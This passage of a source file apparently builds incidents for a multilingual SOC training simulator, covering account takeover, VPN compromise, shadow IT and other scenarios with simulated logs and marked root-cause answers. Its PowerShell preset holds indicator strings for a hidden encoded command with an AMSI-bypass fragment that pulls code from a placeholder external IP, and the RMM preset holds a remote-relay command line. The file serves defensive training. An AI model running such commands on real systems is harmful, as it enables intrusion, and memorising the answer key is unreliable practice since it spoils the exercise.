            label: L('False positive dari skrip monitoring kesehatan login IT.', 'False positive from authorized IT logon health probe.', 'IT監視スクリプトによる誤検知。', 'IT 健康巡检脚本导致的误报。'),
            correct: false,
          },
        ],
        timelineFirst: `[SIEM] Distributed low-and-slow logon failures across 6 users from ${extIp}.`,
      }),
      siemEntries: [
        {
          timestamp: tMinus4,
          eventId: 'EVT-4625',
          category: 'auth',
          severity: 'High',
          sourceIp: extIp,
          targetHost: 'DC-01.nusantara.local',
          targetDeviceId: ep.deviceId,
          user: 'MULTIPLE (6 users)',
          summary: L(
            `Password spray: 1x gagal login per akun pada rina.finance, budi.mkt, linda.hrd, dewi.erp, fajar.hrd dari ${extIp}.`,
            `Password spray: 1x failed attempt each on rina.finance, budi.mkt, linda.hrd, dewi.erp, fajar.hrd from ${extIp}.`,
            `${extIp} から複数社員アカウントへ1回ずつの低速ログイン失敗を検出。`,
            `检测到来自 ${extIp} 对多名员工账号的分散式单次密码试探失败。`,
          ),
          incidentId: code,
        },
        {
          timestamp: officeTime,
          eventId: 'EVT-4624',
          category: 'auth',
          severity: 'Critical',
          sourceIp: extIp,
          targetHost: ep.hostname,
          targetDeviceId: ep.deviceId,
          user: user.username,
          summary: L(
            `Login SSO berhasil untuk ${user.username} dari sumber password spray ${extIp} (UA: python-requests).`,
            `SSO logon succeeded for ${user.username} from password-spray IP ${extIp} (UA: python-requests).`,
            `パスワードスプレー元IP ${extIp} から ${user.username} のSSOログイン成功。`,
            `密码喷洒源 IP ${extIp} 成功登录 ${user.username}（UA: python-requests）。`,
          ),
          incidentId: code,
        },
      ],
      eventEntries: [
        {
          timestamp: officeTime,
          channel: 'Security',
          level: 'Critical',
          eventId: '4624',
          source: 'NusaSSO-ADFS',
          host: ep.hostname,
          deviceId: ep.deviceId,
          user: user.username,
          sourceIp: extIp,
          summary: L(
            `Autentikasi berhasil tanpa MFA dari klien skrip otomatis (${extIp}) tepat setelah pola spray.`,
            `Authentication succeeded without MFA from scripted client (${extIp}) right after spray pattern.`,
            `スプレー試行直後に自動化クライアント (${extIp}) からMFAなしログイン成功。`,
            `密码喷洒后紧接着出现来自脚本客户端 (${extIp}) 的无 MFA 成功登录。`,
          ),
          detail: L(
            `SourceIP: ${extIp} (${extGeo}) | UserAgent: python-requests/2.31 | FailedTargets: 5 | Succeeded: ${user.username}`,
            `SourceIP: ${extIp} (${extGeo}) | UserAgent: python-requests/2.31 | FailedTargets: 5 | Succeeded: ${user.username}`,
            `送信元IP: ${extIp} | UA: python-requests/2.31 | 成功アカウント: ${user.username}`,
            `源 IP: ${extIp} | UA: python-requests/2.31 | 攻破账号: ${user.username}`,
          ),
          suspicious: true,
          collectedAsEvidence: false,
          incidentId: code,
        },
      ],
      connection: {
        deviceId: ep.deviceId,
        hostname: ep.hostname,
        processName: 'NusaSSO-Gateway',
        localPort: 443,
        remoteIp: extIp,
        remotePort: 49210,
        domain: extDomain,
        protocol: 'HTTPS',
        bytesOutKb: 145,
        suspicious: true,
        status: 'Active',
        incidentId: code,
      },
    };
  }

  // ---------------------------------------------------------------------------
  // 22. ACCOUNT TAKEOVER (SESSION COOKIE HIJACK & ROGUE MFA)
  // ---------------------------------------------------------------------------
  if (preset === 'account_takeover') {
    const { ep, user } = pickTargetEndpoint(endpoints, users, busyDeviceIds);
    return {
      incident: baseCase({
        title: L(
          `Account Takeover (ATO): Pembajakan Token & Pendaftaran MFA Baru (${user.username})`,
          `Account Takeover (ATO): Hijacked Session & Rogue MFA Enrollment (${user.username})`,
          `アカウント乗っ取り(ATO)・不正MFAデバイス登録 (${user.username})`,
          `账号接管 (ATO)：会话令牌被盗与异常 MFA 绑定 (${user.username})`,
        ),
        summary: L(
          `Sesi browser aktif milik ${user.username} tiba-tiba dipakai ulang dari ${extIp} (${extGeo}) dan mendaftarkan perangkat autentikator MFA baru tanpa persetujuan user.`,
          `Active browser session for ${user.username} was replayed from ${extIp} (${extGeo}) and registered a new unrecognized MFA authenticator device.`,
          `${user.username} のセッションが ${extIp} から再利用され、見覚えのないMFAデバイスが追加登録されました。`,
          `${user.username} 的活跃会话令牌在 ${extIp} (${extGeo}) 被重放，并擅自绑定了一台未授权 MFA 验证设备。`,
        ),
        severity: 'Critical',
        urgency: 'Critical',
        difficulty: 'L2',
        ep,
        username: user.username,
        sourceIp: extIp,
        scopeAssets: [ep.hostname, user.username, 'NusaSSO MFA Registry'],
        iocs: [extIp, 'SessionReplay:OAuth2', 'MFA-Device:Unknown-Android', 'EVT-4723'],
        requiresIpBlock: true,
        requiresAccountLock: true,
        requiresIsolate: false,
        rootCauseOptions: [
          {
            id: 'rc_ato_ok',
            label: L(
              `Cookie sesi SSO ${user.username} dibajak dan dipakai ulang dari ${extIp} untuk mendaftarkan perangkat MFA penyerang (Account Takeover).`,
              `SSO session cookie for ${user.username} was hijacked and replayed from ${extIp} to enroll an attacker MFA device (Account Takeover).`,
              `${user.username} のSSOセッションCookieが窃取され ${extIp} から不正MFAが登録された。`,
              `${user.username} 的 SSO 会话 Cookie 被盗并在 ${extIp} 重放，攻击者借此绑定了恶意 MFA 设备完成账号接管。`,
            ),
            correct: true,
          },
          {
            id: 'rc_ato_w1',
            label: L('User mengganti ponsel resmi dengan persetujuan tiket HRD.', 'User replaced corporate phone via approved HRD ticket.', '承認済み端末交換によるMFA再登録。', '员工经审批更换手机重新绑定 MFA。'),
            correct: false,
          },
          {
            id: 'rc_ato_w2',
            label: L('Browser cache lokal rusak sehingga perlu restart workstation.', 'Local browser cache corruption requiring a workstation reboot.', 'ブラウザキャッシュ破損。', '本地浏览器缓存损坏。'),
            correct: false,
          },
        ],
        timelineFirst: `[Identity] Session token replay & rogue MFA registration detected for ${user.username}.`,
      }),
      siemEntries: [
        {
          timestamp: tMinus2,
          eventId: 'EVT-4624',
          category: 'auth',
          severity: 'High',
          sourceIp: extIp,
          targetHost: ep.hostname,
          targetDeviceId: ep.deviceId,
          user: user.username,
          summary: L(
            `Anomali token replay: sesi ${user.username} aktif bersamaan di ${ep.ip} dan ${extIp} (${extGeo}).`,
            `Token replay anomaly: ${user.username} session active simultaneously on ${ep.ip} and ${extIp} (${extGeo}).`,
            `トークンリプレイ異常: ${ep.ip} と ${extIp} で同一セッションが同時稼働。`,
            `令牌重放异常：${user.username} 会话同时在 ${ep.ip} 与 ${extIp} (${extGeo}) 活跃。`,
          ),
          incidentId: code,
        },
        {
          timestamp: officeTime,
          eventId: 'EVT-4723',
          category: 'policy',
          severity: 'Critical',
          sourceIp: extIp,
          targetHost: ep.hostname,
          targetDeviceId: ep.deviceId,
          user: user.username,
          summary: L(
            `Perangkat MFA baru "Authenticator-Unknown-99" ditambahkan ke akun ${user.username} dari ${extIp}.`,
            `New MFA factor "Authenticator-Unknown-99" enrolled on ${user.username} from ${extIp}.`,
            `${extIp} から ${user.username} に未登録MFAデバイスが追加されました。`,
            `来自 ${extIp} 的会话为 ${user.username} 绑定了陌生 MFA 设备 "Authenticator-Unknown-99"。`,
          ),
          incidentId: code,
        },
      ],
      eventEntries: [
        {
          timestamp: officeTime,
          channel: 'Security',
          level: 'Critical',
          eventId: '4723',
          source: 'NusaSSO-MFA',
          host: ep.hostname,
          deviceId: ep.deviceId,
          user: user.username,
          sourceIp: extIp,
          summary: L(
            `Pendaftaran MFA tidak dikenal terdeteksi dari IP asing ${extIp} untuk ${user.username}.`,
            `Unrecognized MFA device enrollment from foreign IP ${extIp} for ${user.username}.`,
            `外部IP ${extIp} からの不審なMFA登録イベントを検出。`,
            `检测到来自外部 IP ${extIp} 对 ${user.username} 的异常 MFA 注册操作。`,
          ),
          detail: L(
            `TokenID: sess_88fa12 | OriginIP: ${ep.ip} -> ReplayIP: ${extIp} (${extGeo}) | Factor: TOTP-Unknown`,
            `TokenID: sess_88fa12 | OriginIP: ${ep.ip} -> ReplayIP: ${extIp} (${extGeo}) | Factor: TOTP-Unknown`,
            `TokenID: sess_88fa12 | 正規IP: ${ep.ip} -> 乗っ取りIP: ${extIp}`,
            `TokenID: sess_88fa12 | 原始 IP: ${ep.ip} -> 重放 IP: ${extIp} (${extGeo})`,
          ),
          suspicious: true,
          collectedAsEvidence: false,
          incidentId: code,
        },
      ],
      connection: {
        deviceId: ep.deviceId,
        hostname: ep.hostname,
        processName: 'NusaSSO-Auth',
        localPort: 443,
        remoteIp: extIp,
        remotePort: 58312,
        domain: extDomain,
        protocol: 'HTTPS',
        bytesOutKb: 185,
        suspicious: true,
        status: 'Active',
        incidentId: code,
      },
    };
  }

  // ---------------------------------------------------------------------------
  // 23. SUSPICIOUS OBFUSCATED POWERSHELL & FILELESS RECON
  // ---------------------------------------------------------------------------
  if (preset === 'powershell_obfuscated') {
    const { ep, user } = pickTargetEndpoint(endpoints, users, busyDeviceIds);
    return {
      incident: baseCase({
        title: L(
          `Aktivitas PowerShell Terenkripsi & AMSI Bypass di ${ep.hostname}`,
          `Suspicious Obfuscated PowerShell & AMSI Bypass on ${ep.hostname}`,
          `${ep.hostname} 難読化PowerShell・AMSIバイパス試行検知`,
          `${ep.hostname} 可疑混淆 PowerShell 与 AMSI 绕过尝试`,
        ),
        summary: L(
          `ScriptBlock Logging mendeteksi eksekusi powershell.exe dengan flag -EncodedCommand dan percobaan enumerasi domain AD tanpa file biner di disk.`,
          `ScriptBlock Logging flagged powershell.exe running with -EncodedCommand and fileless AD enumeration commands on ${ep.hostname}.`,
          `ScriptBlockログが -EncodedCommand 付きPowerShellによるファイルレスAD探索を検知。`,
          `ScriptBlock 日志捕获到 powershell.exe 使用 -EncodedCommand 执行无文件域内侦察命令。`,
        ),
        severity: 'High',
        urgency: 'High',
        difficulty: 'L2',
        ep,
        username: user.username,
        sourceIp: extIp,
        scopeAssets: [ep.hostname, user.username, 'PowerShell ScriptBlock', 'AD Recon'],
        iocs: ['powershell.exe -Enc', 'EVT-4104', extIp, `PID:${pid}`],
        requiresProcessKill: true,
        requiresIpBlock: true,
        requiresIsolate: true,
        requiresDeepScan: true,
        rootCauseOptions: [
          {
            id: 'rc_ps_ok',
            label: L(
              `Skrip PowerShell fileless terenkripsi mencoba bypass AMSI, memindai AD, dan menarik payload dari ${extIp}.`,
              `Fileless obfuscated PowerShell script attempted AMSI bypass, AD recon, and remote staging from ${extIp}.`,
              `難読化PowerShellがAMSI回避・AD探索・${extIp} からのペイロード取得を試みた。`,
              `无文件混淆 PowerShell 脚本尝试绕过 AMSI、侦察域信息并从 ${extIp} 拉取载荷。`,
            ),
            correct: true,
          },
          {
            id: 'rc_ps_w1',
            label: L('Skrip login GPO resmi dari Domain Controller DC-01.', 'Official GPO logon script pushed by Domain Controller DC-01.', 'DC-01からの正規GPOログオンスクリプト。', '域控 DC-01 下发的合法 GPO 登录脚本。'),
            correct: false,
          },
          {
            id: 'rc_ps_w2',
            label: L('Pembaruan rutin driver printer MFP-01.', 'Routine MFP-01 printer driver update.', '複合機MFP-01の定期ドライバ更新。', 'MFP-01 打印机驱动例行更新。'),
            correct: false,
          },
        ],
        timelineFirst: `[EDR] Encoded PowerShell ScriptBlock (EVT-4104) flagged on ${ep.hostname}.`,
      }),
      siemEntries: [
        {
          timestamp: tMinus2,
          eventId: 'EVT-4104',
          category: 'malware',
          severity: 'High',
          sourceIp: extIp,
          targetHost: ep.hostname,
          targetDeviceId: ep.deviceId,
          user: user.username,
          summary: L(
            `PowerShell -WindowStyle Hidden -EncodedCommand terdeteksi mencoba bypass AMSI di ${ep.hostname}.`,
            `PowerShell -WindowStyle Hidden -EncodedCommand attempted AMSI bypass on ${ep.hostname}.`,
            `${ep.hostname} でAMSIバイパスを試みる難読化PowerShellを検出。`,
            `在 ${ep.hostname} 检测到尝试绕过 AMSI 的隐藏编码 PowerShell 执行。`,
          ),
          incidentId: code,
        },
        {
          timestamp: officeTime,
          eventId: 'EVT-5156',
          category: 'network',
          severity: 'High',
          sourceIp: extIp,
          targetHost: ep.hostname,
          targetDeviceId: ep.deviceId,
          user: user.username,
          summary: L(
            `PowerShell (PID ${pid}) mengunduh modul memori in-memory dari ${extIp}:443.`,
            `PowerShell (PID ${pid}) fetched in-memory script module from ${extIp}:443.`,
            `PowerShell (PID ${pid}) が ${extIp}:443 からメモリ上モジュールを取得。`,
            `PowerShell (PID ${pid}) 正从 ${extIp}:443 拉取内存执行模块。`,
          ),
          incidentId: code,
        },
      ],
      eventEntries: [
        {
          timestamp: officeTime,
          channel: 'Application',
          level: 'Critical',
          eventId: '4104',
          source: 'Microsoft-Windows-PowerShell',
          host: ep.hostname,
          deviceId: ep.deviceId,
          user: user.username,
          sourceIp: extIp,
          processName: 'powershell.exe',
          pid,
          summary: L(
            `ScriptBlock mencurigakan: [Ref].Assembly.GetType('AmsiUtils') + Invoke-Expression dari ${extIp}.`,
            `Suspicious ScriptBlock: [Ref].Assembly.GetType('AmsiUtils') + Invoke-Expression from ${extIp}.`,
            `不審ScriptBlock: AMSI回避および ${extIp} からのInvoke-Expression実行。`,
            `可疑 ScriptBlock：包含 AmsiUtils 绕过特征与指向 ${extIp} 的 Invoke-Expression。`,
          ),
          detail: L(
            `PID: ${pid} | Parent: winword.exe | Cmd: powershell.exe -NoP -W Hidden -Enc SQBFAFgA... | Remote: ${extIp}:443`,
            `PID: ${pid} | Parent: winword.exe | Cmd: powershell.exe -NoP -W Hidden -Enc SQBFAFgA... | Remote: ${extIp}:443`,
            `PID: ${pid} | 親: winword.exe | 宛先: ${extIp}:443`,
            `PID: ${pid} | 父进程: winword.exe | 远端: ${extIp}:443`,
          ),
          suspicious: true,
          collectedAsEvidence: false,
          incidentId: code,
        },
      ],
      process: {
        deviceId: ep.deviceId,
        hostname: ep.hostname,
        pid,
        name: 'powershell.exe',
        user: user.username,
        cpuPct: 41,
        memMb: 204,
        commandLine: `powershell.exe -NoP -W Hidden -Enc SQBFAFgA... (${extIp})`,
        signed: false,
        suspicious: true,
        status: 'Running',
        incidentId: code,
      },
      connection: {
        deviceId: ep.deviceId,
        hostname: ep.hostname,
        processName: 'powershell.exe',
        localPort: 54710,
        remoteIp: extIp,
        remotePort: 443,
        domain: extDomain,
        protocol: 'HTTPS',
        bytesOutKb: 520,
        suspicious: true,
        status: 'Active',
        incidentId: code,
      },
    };
  }

  // ---------------------------------------------------------------------------
  // 24. UNAUTHORIZED REMOTE ACCESS (UNAPPROVED RMM AGENT)
  // ---------------------------------------------------------------------------
  if (preset === 'unauth_remote_access') {
    const { ep, user } = pickTargetEndpoint(endpoints, users, busyDeviceIds);
    return {
      incident: baseCase({
        title: L(
          `Unauthorized Remote Access: Agen RMM Ilegal (QuickRelayRMM) di ${ep.hostname}`,
          `Unauthorized Remote Access: Unapproved RMM Agent (QuickRelayRMM) on ${ep.hostname}`,
          `${ep.hostname} 無許可リモート管理ツール (QuickRelayRMM) 検知`,
          `${ep.hostname} 检测到未授权远程控制工具 (QuickRelayRMM)`,
        ),
        summary: L(
          `EDR mendeteksi aplikasi remote desktop pihak ketiga tidak resmi (QuickRelayRMM.exe) terpasang sebagai service dan membuka relay persisten ke ${extIp}.`,
          `EDR detected an unapproved third-party remote desktop tool (QuickRelayRMM.exe) installed as a service with an active relay to ${extIp}.`,
          `承認外の遠隔操作ツール (QuickRelayRMM.exe) がサービス登録され ${extIp} へ常時接続しています。`,
          `EDR 发现未获批准的第三方远控软件 (QuickRelayRMM.exe) 被注册为系统服务，并向 ${extIp} 保持长连接。`,
        ),
        severity: 'High',
        urgency: 'High',
        difficulty: 'L2',
        ep,
        username: user.username,
        sourceIp: extIp,
        scopeAssets: [ep.hostname, user.username, 'QuickRelayRMM Service'],
        iocs: ['QuickRelayRMM.exe', extIp, 'TCP/7070', 'EVT-7045'],
        requiresProcessKill: true,
        requiresIpBlock: true,
        requiresPersistenceRemoval: true,
        requiresIsolate: true,
        rootCauseOptions: [
          {
            id: 'rc_rmm_ok',
            label: L(
              `Agen remote access ilegal QuickRelayRMM.exe dipasang sebagai service persisten untuk akses jarak jauh tanpa izin dari ${extIp}.`,
              `Unauthorized RMM agent QuickRelayRMM.exe was installed as a persistent service granting remote control from ${extIp}.`,
              `無許可RMMツール QuickRelayRMM.exe が常駐サービス化され ${extIp} から遠隔操作が可能になっていた。`,
              `未授权远控代理 QuickRelayRMM.exe 被安装为持久化服务，允许 ${extIp} 绕过审批远程控制主机。`,
            ),
            correct: true,
          },
          {
            id: 'rc_rmm_w1',
            label: L('Sesi NusaRemote Assist resmi yang disetujui IT Support.', 'Official IT Support NusaRemote Assist session.', 'IT部門承認済みのNusaRemote Assistセッション。', 'IT 支持部批准的官方远程协助会话。'),
            correct: false,
          },
          {
            id: 'rc_rmm_w2',
            label: L('Kabel DisplayPort monitor kendor menyebabkan layar berkedip.', 'Loose DisplayPort cable causing monitor flicker.', 'DisplayPortケーブル緩み。', 'DisplayPort 显示器线缆松动。'),
            correct: false,
          },
        ],
        timelineFirst: `[EDR] Unapproved RMM binary QuickRelayRMM.exe registered as service on ${ep.hostname}.`,
      }),
      siemEntries: [
        {
          timestamp: tMinus2,
          eventId: 'EVT-7045',
          category: 'policy',
          severity: 'High',
          sourceIp: extIp,
          targetHost: ep.hostname,
          targetDeviceId: ep.deviceId,
          user: user.username,
          summary: L(
            `Service baru "QuickRelayRMM" (unapproved RMM) didaftarkan di ${ep.hostname}.`,
            `New unapproved RMM service "QuickRelayRMM" installed on ${ep.hostname}.`,
            `${ep.hostname} に無許可RMMサービス "QuickRelayRMM" が登録されました。`,
            `${ep.hostname} 注册了未授权远控服务 "QuickRelayRMM"。`,
          ),
          incidentId: code,
        },
        {
          timestamp: officeTime,
          eventId: 'EVT-5156',
          category: 'network',
          severity: 'High',
          sourceIp: extIp,
          targetHost: ep.hostname,
          targetDeviceId: ep.deviceId,
          user: user.username,
          summary: L(
            `Sesi kendali jarak jauh aktif keluar dari QuickRelayRMM.exe ke relay ${extIp}:7070.`,
            `Active outbound remote-control relay from QuickRelayRMM.exe to ${extIp}:7070.`,
            `QuickRelayRMM.exe からリレー ${extIp}:7070 へ遠隔制御セッション確立。`,
            `QuickRelayRMM.exe 正在向中继服务器 ${extIp}:7070 维持远程桌面通道。`,
          ),
          incidentId: code,
        },
      ],
      eventEntries: [
        {
          timestamp: officeTime,
          channel: 'System',
          level: 'Critical',
          eventId: '7045',
          source: 'Service Control Manager',
          host: ep.hostname,
          deviceId: ep.deviceId,
          user: user.username,
          sourceIp: extIp,
          processName: 'QuickRelayRMM.exe',
          pid,
          summary: L(
            `Layanan RMM tidak sah "QuickRelayRMM" diinstal di luar standar NusaRemote Assist.`,
            `Unapproved RMM service "QuickRelayRMM" installed outside NusaRemote Assist policy.`,
            `社内標準外のRMMサービス "QuickRelayRMM" が導入されました。`,
            `系统安装了不符合公司规范的第三方远控服务 "QuickRelayRMM"。`,
          ),
          detail: L(
            `ImagePath: C:\\ProgramData\\QuickRelay\\QuickRelayRMM.exe --unattended | Relay: ${extIp}:7070`,
            `ImagePath: C:\\ProgramData\\QuickRelay\\QuickRelayRMM.exe --unattended | Relay: ${extIp}:7070`,
            `パス: C:\\ProgramData\\QuickRelay\\QuickRelayRMM.exe | 中継: ${extIp}:7070`,
            `路径: C:\\ProgramData\\QuickRelay\\QuickRelayRMM.exe | 中继: ${extIp}:7070`,
          ),
          suspicious: true,
          collectedAsEvidence: false,
          incidentId: code,
        },
      ],
      process: {
        deviceId: ep.deviceId,
        hostname: ep.hostname,
        pid,
        name: 'QuickRelayRMM.exe',
        user: 'SYSTEM',
        cpuPct: 22,
        memMb: 148,
        commandLine: `QuickRelayRMM.exe --unattended --relay ${extIp}:7070`,
        signed: false,
        suspicious: true,
        status: 'Running',
        incidentId: code,
      },
      connection: {
        deviceId: ep.deviceId,
        hostname: ep.hostname,
        processName: 'QuickRelayRMM.exe',
        localPort: 56210,
        remoteIp: extIp,
        remotePort: 7070,
        domain: extDomain,
        protocol: 'TCP',
        bytesOutKb: 890,
        suspicious: true,
        status: 'Active',
        incidentId: code,
      },
      persistence: {
        deviceId: ep.deviceId,
        hostname: ep.hostname,
        kind: 'rmm_agent',
        name: 'Service: QuickRelayRMM',
        location: 'HKLM\\SYSTEM\\CurrentControlSet\\Services\\QuickRelayRMM',
        detail: L(
          'Service unattended remote-access tidak sah yang otomatis aktif setiap startup.',
          'Unauthorized unattended remote-access service set to auto-start on boot.',
          '起動時に自動実行される無許可リモート操作サービス。',
          '随系统自启的未授权无人值守远程控制服务。',
        ),
        suspicious: true,
        status: 'Active',
        incidentId: code,
      },
    };
  }

  // ---------------------------------------------------------------------------
  // 25. VPN COMPROMISE & INTERNAL SUBNET RECONNAISSANCE
  // ---------------------------------------------------------------------------
  if (preset === 'vpn_compromise') {
    const { ep, user } = pickTargetEndpoint(endpoints, users, busyDeviceIds, ['finance_pc_02', 'hrd_pc_01', 'marketing_pc_03']);
    return {
      incident: baseCase({
        title: L(
          `Kompromi VPN: Tunnel ${user.username} dari ${extIp} Memindai VLAN Internal`,
          `VPN Compromise: Hijacked ${user.username} Tunnel Scanning Internal VLANs`,
          `VPN侵害: ${extIp} からの ${user.username} トンネルが社内VLANをスキャン`,
          `VPN 沦陷：来自 ${extIp} 的 ${user.username} 隧道正在扫描内网 VLAN`,
        ),
        summary: L(
          `Gateway NusaVPN melaporkan sesi tunnel aktif milik ${user.username} dari ${extIp} (${extGeo}) yang tiba-tiba melakukan sweep SMB/RDP ke subnet 10.10.2.0/24.`,
          `NusaVPN Gateway reported an active tunnel for ${user.username} from ${extIp} (${extGeo}) performing rapid SMB/RDP sweeps across 10.10.2.0/24.`,
          `NusaVPNゲートウェイが ${extIp} からの不審なVPNセッションによる社内SMB/RDPスキャンを検知。`,
          `NusaVPN 网关监测到来自 ${extIp} (${extGeo}) 的 ${user.username} 隧道正对 10.10.2.0/24 进行高频 SMB/RDP 扫描。`,
        ),
        severity: 'Critical',
        urgency: 'Critical',
        difficulty: 'L3',
        ep,
        username: user.username,
        sourceIp: extIp,
        scopeAssets: ['NusaVPN Gateway', user.username, ep.hostname, 'VLAN 10 (Finance)'],
        iocs: [extIp, 'VPN-Tunnel:#4421', 'TCP/445+3389 Sweep', 'EVT-5156'],
        recommendEscalate: true,
        requiresIpBlock: true,
        requiresAccountLock: true,
        requiresIsolate: false,
        rootCauseOptions: [
          {
            id: 'rc_vpn_ok',
            label: L(
              `Kredensial & profil VPN ${user.username} dicuri lalu dipakai dari ${extIp} untuk memindai layanan SMB/RDP jaringan internal.`,
              `VPN credentials/profile for ${user.username} were stolen and used from ${extIp} to scan internal SMB/RDP hosts.`,
              `${user.username} のVPN認証情報が窃取され ${extIp} から社内SMB/RDP探索に悪用された。`,
              `${user.username} 的 VPN 凭据/配置文件被盗，攻击者从 ${extIp} 接入隧道并扫描内网 SMB/RDP 服务。`,
            ),
            correct: true,
          },
          {
            id: 'rc_vpn_w1',
            label: L('Rute split-tunnel VPN belum dikonfigurasi pada laptop hybrid.', 'Split-tunnel VPN route missing on hybrid laptop.', 'スプリットトンネル設定不足。', '混合办公笔记本缺少分流路由配置。'),
            correct: false,
          },
          {
            id: 'rc_vpn_w2',
            label: L('False positive dari jadwal backup malam NAS-01.', 'False positive from scheduled nightly NAS-01 backup.', 'NAS-01の定期バックアップによる誤検知。', 'NAS-01 定时备份引起的误报。'),
            correct: false,
          },
        ],
        timelineFirst: `[VPN-GW] Compromised VPN tunnel (${extIp}) scanning internal VLANs as ${user.username}.`,
      }),
      siemEntries: [
        {
          timestamp: tMinus4,
          eventId: 'EVT-4624',
          category: 'auth',
          severity: 'High',
          sourceIp: extIp,
          targetHost: 'VPN-GW-01',
          targetDeviceId: ep.deviceId,
          user: user.username,
          summary: L(
            `Koneksi NusaVPN diterima untuk ${user.username} dari ${extIp} (${extGeo}) sementara user sedang login lokal di ${ep.hostname}.`,
            `NusaVPN tunnel established for ${user.username} from ${extIp} (${extGeo}) while user is logged in locally on ${ep.hostname}.`,
            `${ep.hostname} で社内勤務中の ${user.username} 名義で ${extIp} からVPN接続確立。`,
            `员工正在 ${ep.hostname} 现场办公时，${extIp} (${extGeo}) 使用 ${user.username} 建立了 NusaVPN 隧道。`,
          ),
          incidentId: code,
        },
        {
          timestamp: officeTime,
          eventId: 'EVT-5156',
          category: 'network',
          severity: 'Critical',
          sourceIp: extIp,
          targetHost: ep.hostname,
          targetDeviceId: ep.deviceId,
          user: user.username,
          summary: L(
            `Tunnel VPN ${extIp} memindai 48 host internal pada port TCP/445 (SMB) & TCP/3389 (RDP).`,
            `VPN tunnel ${extIp} swept 48 internal hosts on TCP/445 (SMB) & TCP/3389 (RDP).`,
            `VPNトンネル ${extIp} が社内48台へSMB/RDPスキャンを実行中。`,
            `VPN 隧道 ${extIp} 正在扫描 48 台内网主机的 SMB/RDP 端口。`,
          ),
          incidentId: code,
        },
      ],
      eventEntries: [
        {
          timestamp: officeTime,
          channel: 'Security',
          level: 'Critical',
          eventId: '5156',
          source: 'NusaVPN-IDS',
          host: ep.hostname,
          deviceId: ep.deviceId,
          user: user.username,
          sourceIp: extIp,
          summary: L(
            `Anomali Impossible Travel VPN + pemindaian port internal dari ${extIp} (${extGeo}).`,
            `VPN Impossible Travel + internal subnet port sweep from ${extIp} (${extGeo}).`,
            `VPN不可能な移動＋社内サブネットスキャンを検知 (${extIp})。`,
            `VPN 异地并发登录 + 内网网段端口扫描告警 (${extIp})。`,
          ),
          detail: L(
            `TunnelIP: 10.88.0.41 | ExternalPeer: ${extIp} (${extGeo}) | LocalWorkstation: ${ep.ip} | Targets: 10.10.2.1-48`,
            `TunnelIP: 10.88.0.41 | ExternalPeer: ${extIp} (${extGeo}) | LocalWorkstation: ${ep.ip} | Targets: 10.10.2.1-48`,
            `トンネルIP: 10.88.0.41 | 外部IP: ${extIp} | 社内端末: ${ep.ip}`,
            `隧道 IP: 10.88.0.41 | 外部对端: ${extIp} | 本地主机: ${ep.ip}`,
          ),
          suspicious: true,
          collectedAsEvidence: false,
          incidentId: code,
        },
      ],
      connection: {
        deviceId: ep.deviceId,
        hostname: ep.hostname,
        processName: 'NusaVPN-Gateway',
        localPort: 443,
        remoteIp: extIp,
        remotePort: 51820,
        domain: extDomain,
        protocol: 'UDP',
        bytesOutKb: 1120,
        suspicious: true,
        status: 'Active',
        incidentId: code,
      },
    };
  }

  // ---------------------------------------------------------------------------
  // 26. SHADOW IT & UNAPPROVED SAAS CLOUD SYNC
  // ---------------------------------------------------------------------------
  if (preset === 'shadow_it_saas') {
    const { ep, user } = pickTargetEndpoint(endpoints, users, busyDeviceIds, ['marketing_pc_01', 'marketing_pc_03', 'hrd_pc_02']);
    return {
      incident: baseCase({
        title: L(
          `Shadow IT: Aplikasi Cloud Sync Pribadi (DropSyncPersonal) di ${ep.hostname}`,
          `Shadow IT: Unapproved Cloud Sync Client (DropSyncPersonal) on ${ep.hostname}`,
          `${ep.hostname} シャドーIT・無許可クラウド同期ツール検知`,
          `${ep.hostname} 影子 IT：未授权个人云同步客户端 (DropSyncPersonal)`,
        ),
        summary: L(
          `Sensor DLP mendeteksi aplikasi cloud pribadi tidak terdaftar (DropSyncPersonal.exe) di ${ep.hostname} menyinkronkan folder dokumen internal ke penyimpanan publik (${extDomain}).`,
          `DLP sensor flagged an unapproved personal cloud sync app (DropSyncPersonal.exe) on ${ep.hostname} uploading corporate folders to ${extDomain}.`,
          `DLPが未承認の個人クラウド同期アプリ (DropSyncPersonal.exe) による社内資料の外部同期を検知。`,
          `DLP 探针发现 ${ep.hostname} 运行未授权个人云盘客户端 (DropSyncPersonal.exe)，正向 ${extDomain} 同步内部文档。`,
        ),
        severity: 'Medium',
        urgency: 'Medium',
        difficulty: 'L1',
        ep,
        username: user.username,
        sourceIp: extIp,
        scopeAssets: [ep.hostname, user.username, 'DLP Egress Policy'],
        iocs: ['DropSyncPersonal.exe', extDomain, extIp, 'EVT-5156'],
        requiresProcessKill: true,
        requiresIpBlock: true,
        requiresIsolate: false,
        rootCauseOptions: [
          {
            id: 'rc_shadow_ok',
            label: L(
              `Karyawan memasang aplikasi Shadow IT (DropSyncPersonal.exe) tanpa persetujuan IT sehingga dokumen kantor tersinkron ke cloud pribadi ${extDomain}.`,
              `Employee installed an unapproved Shadow IT client (DropSyncPersonal.exe) syncing corporate documents to personal cloud ${extDomain}.`,
              `社員がIT未承認のシャドーITツールを導入し社内文書が個人クラウド ${extDomain} へ同期された。`,
              `员工私自安装影子 IT 客户端 (DropSyncPersonal.exe)，导致公司文档自动同步至未受控个人云盘 ${extDomain}。`,
            ),
            correct: true,
          },
          {
            id: 'rc_shadow_w1',
            label: L('Ransomware mengenkripsi seluruh partisi server NAS-01.', 'Ransomware encrypted the entire NAS-01 server volume.', 'ランサムウェアによるNAS暗号化。', '勒索软件加密了 NAS-01 全部磁盘。'),
            correct: false,
          },
          {
            id: 'rc_shadow_w2',
            label: L('Sinkronisasi resmi Windows Update dari Microsoft.', 'Authorized Windows Update sync from Microsoft.', '正規のWindows Update通信。', '微软官方系统更新同步流量。'),
            correct: false,
          },
        ],
        timelineFirst: `[DLP] Unapproved Shadow IT cloud sync client detected on ${ep.hostname}.`,
      }),
      siemEntries: [
        {
          timestamp: tMinus2,
          eventId: 'EVT-4688',
          category: 'policy',
          severity: 'Medium',
          sourceIp: ep.ip,
          targetHost: ep.hostname,
          targetDeviceId: ep.deviceId,
          user: user.username,
          summary: L(
            `Aplikasi Shadow IT tidak disetujui "DropSyncPersonal.exe" dijalankan oleh ${user.username}.`,
            `Unapproved Shadow IT binary "DropSyncPersonal.exe" launched by ${user.username}.`,
            `未承認シャドーITアプリ "DropSyncPersonal.exe" が起動されました。`,
            `${user.username} 启动了未授权影子 IT 软件 "DropSyncPersonal.exe"。`,
          ),
          incidentId: code,
        },
        {
          timestamp: officeTime,
          eventId: 'EVT-5156',
          category: 'network',
